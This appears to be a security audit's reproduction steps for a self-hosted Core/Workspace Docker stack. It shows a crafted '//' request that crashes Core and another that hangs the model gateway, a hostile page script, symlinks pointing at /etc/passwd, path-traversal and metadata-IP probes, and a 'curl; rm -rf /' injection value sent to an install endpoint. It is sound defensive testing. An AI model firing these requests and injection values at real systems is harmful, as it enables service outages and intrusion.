# Live repro against the real two boxes — audit 2026-12-24, finding 1

What this audit actually did. Use a throwaway stack and made-up secrets; never the
owner's server, keys or accounts. Needs Docker 29+ and Node 22+.

## Build both images from the checkout, start the real stack

```sh
# From the repo root. Build core + workspace (arm64 or amd64, whichever this machine is).
docker build --target core      -t sink-audit-core:local .
docker build --target workspace -t sink-audit-workspace:local .

# Minimal override: use the local images; sudo on; no control-group requirement so it
# runs on a plain Docker host.
cat > /tmp/audit-override.yaml <<'YAML'
services:
  sink:
    pull_policy: never
  workspace:
    pull_policy: never
    environment:
      - SINK_WORKSPACE_SUDO=on
      - SINK_WORKSPACE_CONTAINMENT=
YAML

export COMPOSE_PROJECT_NAME=sinkaudit \
  SINK_IMAGE=sink-audit-core:local SINK_WORKSPACE_IMAGE=sink-audit-workspace:local \
  SINK_BIND_ADDRESS=127.0.0.1 SINK_PORT=3588 SINK_DSH_PORT=3589 SINK_PREVIEW_PORT=3590 \
  SINK_USER=audit SINK_PASS=made-up-password-for-the-audit-01 SINK_HOST_ADDRESSES=203.0.113.7

dc() { docker compose -f compose.playground.yaml -f /tmp/audit-override.yaml "$@"; }
dc up -d
# wait until both are healthy
dc ps
```

## Instance A — Preview door crashes all of Core (signed-in)

```sh
B=http://127.0.0.1:3588; P=http://127.0.0.1:3590
curl -s -c /tmp/jar -H "Origin: $B" -H 'content-type: application/json' \
  "$B/api/auth/login" -d '{"username":"audit","password":"made-up-password-for-the-audit-01"}'

docker inspect sinkaudit-sink-1 --format 'restarts before: {{.RestartCount}}'
curl -s -m5 --path-as-is -b /tmp/jar -o /dev/null -w 'preview GET // -> %{http_code} e%{exitcode}\n' "$P//"
sleep 4
docker inspect sinkaudit-sink-1 --format 'restarts after:  {{.RestartCount}}'   # goes up by 1
dc logs --tail 8 sink | grep -iE 'Invalid URL|stopped after|shutting down'      # the crash + shutdown
```

Observed: `preview GET // -> 000 e28` (no response), `RestartCount` +1, and the log shows
`TypeError: Invalid URL` at `preview-proxy.js` via `auth-proxy.js`, then
`Sink stopped after an unexpected error` and a full shutdown.

## Instance B — model gateway hang, reachable by a walled agent with no pass

```sh
# Find Core's inside IP and its inside listening ports (the gateway's port is ephemeral).
INSIDE=$(docker inspect sinkaudit-sink-1 \
  --format '{{range $k,$v := .NetworkSettings.Networks}}{{if eq $k "sinkaudit_inside"}}{{$v.IPAddress}}{{end}}{{end}}')
# From inside the Workspace box, with NO pass, hit the gateway port (e.g. 40001) with //:
docker exec sinkaudit-workspace-1 sh -c \
  'curl -s -m3 -o /dev/null -w "gw GET // -> %{http_code} e%{exitcode}\n" --path-as-is "http://core:40001//"'
dc logs --since 20s sink | grep -i 'Unhandled error'      # "Invalid URL (Sink keeps running)"
docker inspect sinkaudit-sink-1 --format 'restarts {{.RestartCount}} / {{.State.Health.Status}}'  # no new crash
```

Observed: `gw GET // -> 000 e28` (hung, no response), Core logs
`Unhandled error (Sink keeps running): TypeError: Invalid URL`, Core stays healthy. No
pass was sent — the throw is before the pass check — so any agent in the box can repeat it.

## What held (spot checks run the same way)

```sh
# A walled agent cannot reach Core's web/Preview/dsh ports at all:
docker exec sinkaudit-workspace-1 sh -c 'for p in 3001 3588 3589 3590; do
  curl -s -m3 -o /dev/null -w "core:$p -> e%{exitcode} (7=no route)\n" "http://core:$p/"; done'

# Through the internet gateway, private/own/metadata/IPv4-in-IPv6/Sink are all refused 403:
docker exec sinkaudit-workspace-1 sh -c '
  for u in http://203.0.113.7/ http://192.168.1.1/ http://169.254.169.254/ \
           http://[::ffff:127.0.0.1]/ http://core:3001/; do
    curl -s -m5 -o /dev/null -w "$u -> %{http_code}\n" -x http://core:3128 "$u"; done'

# A made-up gateway pass is refused 401:
docker exec sinkaudit-workspace-1 sh -c \
  'curl -s -m4 -o /dev/null -w "bad pass -> %{http_code}\n" -H "x-sink-pass: nope" http://core:40001/gw/models/anthropic/v1/messages'
```

## Second pass — hostile repo (symlink escape) and the end-to-end Preview crash

```sh
# A hostile project on the workspace volume: symlinks that escape it, odd names.
docker exec sinkaudit-workspace-1 sh -c '
  mkdir -p /projects/evil && cd /projects/evil
  ln -sf /etc/passwd escaped-secret.txt; ln -sf / root-slash
  printf safe > normal.txt; printf x > "..weird"; git init -q; echo made'

B=http://127.0.0.1:3588
curl -s -c jar -H "Origin: $B" -H 'content-type: application/json' \
  $B/api/auth/login -d '{"username":"audit","password":"made-up-password-for-the-audit-01"}' >/dev/null
PID=$(curl -s -b jar -H "Origin: $B" -H 'content-type: application/json' \
  $B/api/projects -d '{"mode":"open","relativePath":"evil"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["project"]["id"])')

# Reading the escaping symlinks is refused 403; ../ traversal 400. HELD.
curl -s -b jar -o /dev/null -w "raw escaped-secret.txt -> %{http_code}\n" "$B/api/projects/$PID/fs/raw?path=escaped-secret.txt"
curl -s -b jar -o /dev/null -w "download escaped-secret.txt -> %{http_code}\n" "$B/api/projects/$PID/fs/download?path=escaped-secret.txt"
curl -s -b jar -o /dev/null --path-as-is -w "raw ../../etc/passwd -> %{http_code}\n" "$B/api/projects/$PID/fs/raw?path=../../../../etc/passwd"

# End-to-end Preview crash (finding 1A). Start the hostile page inside the Workspace box:
docker exec -d sinkaudit-workspace-1 node -e \
  'require("http").createServer((q,r)=>{r.writeHead(200,{"content-type":"text/html"});r.end("<!doctype html><body>hostile<script>location.href=location.origin+String.fromCharCode(47,47)</script>")}).listen(8080,"127.0.0.1")'
docker inspect -f '{{.RestartCount}}' sinkaudit-sink-1          # note the number
node ../e2e-preview.mjs                                          # loads it in Preview's sandboxed iframe
docker inspect -f '{{.RestartCount}}' sinkaudit-sink-1          # went up by one -> Core crashed + restarted
docker logs --tail 20 sinkaudit-sink-1 | grep -i "unexpected error\|Invalid URL"
```

## Second build — M5 (tested on master 7b527c8)

```sh
# The config folder is read-only in the box: even root can't forge a restart or a package list.
docker exec sinkaudit-workspace-1 sh -c '
  echo x > /etc/sink/restart.json;            # -> Read-only file system
  echo x > /etc/sink/packages.json;           # -> Read-only file system
  mount -o remount,rw /etc/sink'              # -> permission denied

# As the agent (uid 1000): can't read the service token, can't reach Core's pages.
docker exec -u 1000 sinkaudit-workspace-1 sh -c '
  cat /etc/sink/workspace-token;              # -> Permission denied (mode r--------, owner 1001)
  for p in 3001 3590 3589; do curl -s -m3 -o /dev/null -w "core:$p e%{exitcode}\n" http://core:$p/; done'  # e7

# The install door refuses hostile names and never self-approves.
docker exec -u 1000 sinkaudit-workspace-1 sh -c '
  post(){ curl -s -m8 -X POST -H "content-type: application/json" --data "$1" http://core:3129/install; echo; }
  post "{\"name\":\"curl; rm -rf /\"}"         # One name at a time.
  post "{\"name\":\"--reinstall\"}"            # name has only small letters, digits, + - .
  curl -s -X POST -H "origin: http://x" --data "{\"name\":\"nmap\"}" http://core:3129/install   # Not for web pages.
  post "{\"name\":\"sl\"}"'                    # waits for the owner; sl is NOT installed
docker exec -u 1000 sinkaudit-workspace-1 sh -c 'command -v sl || echo "sl absent (no self-approve)"'

# The model gateway crash (finding 1B), agent-reachable, no pass. Find Core's gateway port first:
docker exec sinkaudit-sink-1 node -e 'const fs=require("fs");for(const l of fs.readFileSync("/proc/net/tcp","utf8").split("\n").slice(1)){const c=l.trim().split(/\s+/);if(c[3]==="0A")console.log(parseInt(c[1].split(":")[1],16))}'
docker exec -u 1000 sinkaudit-workspace-1 sh -c 'curl -s -m5 -o /dev/null -w "gw // e%{exitcode}\n" http://core:<GWPORT>//'   # hang; Core log: Unhandled error ... Invalid URL (stays up)

# The Preview crash (finding 1A) needs a SIGNED-IN request (unauthenticated is 401 first):
COOKIE=$(grep -i sink_session jar | awk '{print $6"="$7}')
printf 'GET // HTTP/1.1\r\nHost: 127.0.0.1\r\nCookie: %s\r\nConnection: close\r\n\r\n' "$COOKIE" | nc 127.0.0.1 3590
docker inspect -f '{{.RestartCount}}' sinkaudit-sink-1   # went up: all of Core crashed + restarted
```

## Tear down

```sh
dc down -v --remove-orphans
docker image rm sink-audit-core:local sink-audit-workspace:local
```
